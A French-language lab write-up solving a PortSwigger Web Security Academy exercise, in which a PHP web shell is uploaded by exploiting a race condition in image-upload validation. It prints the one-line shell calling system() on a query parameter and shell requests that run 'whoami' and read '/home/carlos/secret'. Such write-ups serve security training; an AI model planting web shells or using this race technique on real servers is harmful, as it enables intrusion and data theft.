---
icon: file-arrow-up
---

# Web shell par condition de course

### Web shell upload via race condition

{% embed url="https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition" %}

**Objectif du laboratoire**

Ce laboratoire présente une fonctionnalité d’upload d’images avec une validation apparemment robuste.\
Cependant, il est possible de contourner cette validation en exploitant une **condition de course** pendant le traitement du fichier.

L’objectif est de téléverser un web shell PHP, puis de l’utiliser pour lire le fichier sensible :\
`/home/carlos/secret`.

**Contexte**

* Authentification possible avec : `wiener:peter`
* Seuls les fichiers **JPG** et **PNG** sont autorisés
* La réponse du serveur prend environ **1 à 2 secondes**, ce qui suggère un traitement asynchrone exploitable

**Tentative initiale**

On tente d’uploader un fichier PHP classique :

```php
?php
system($_GET['cmd']);
?>
```

Résultat :

* Refus du serveur
* Message indiquant que seuls les fichiers JPG et PNG sont acceptés

{% hint style="danger" %}
Sorry, only JPG & PNG files are allowed Sorry, there was an error uploading your file.
{% endhint %}

**Observation clé**

Un **délai perceptible** existe entre :

1. Le moment où le fichier est écrit sur le disque
2. Le moment où la validation est terminée et le fichier potentiellement supprimé

Ce laps de temps ouvre la porte à une condition de course.

<figure><img src="../../.gitbook/assets/{BCD59826-AE27-4A5D-9DA9-58B8B364B135}.png" alt=""><figcaption></figcaption></figure>

**Exploitation de la condition de course**

Lancer une attaque avec **Intruder** (ou un outil équivalent)

* Envoi répété et rapide de la requête d’upload
* Payload nul ou répétitif, exécuté en boucle

<figure><img src="../../.gitbook/assets/{4B4B4B94-EF40-47BB-8775-257EFA76076D}.png" alt=""><figcaption></figcaption></figure>

Pendant que le serveur traite les uploads :

* Rafraîchir continuellement l’URL du fichier supposé

```bash
/files/avatars/cmd.php?cmd=whoami
```

À un moment donné, le fichier est accessible **avant** que la validation ne l’invalide

* Le code PHP est alors interprété par le serveur

<figure><img src="../../.gitbook/assets/{3062563A-C86B-48E3-8D98-A81862460BB1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation du web shell**

Une fois l’exécution confirmée, on peut lire le fichier secret :

```bash
/files/avatars/cmd.php?cmd=cat /home/carlos/secret
```

<figure><img src="../../.gitbook/assets/{D67F309F-B210-4E8D-9911-620183C6F16A}.png" alt=""><figcaption></figcaption></figure>
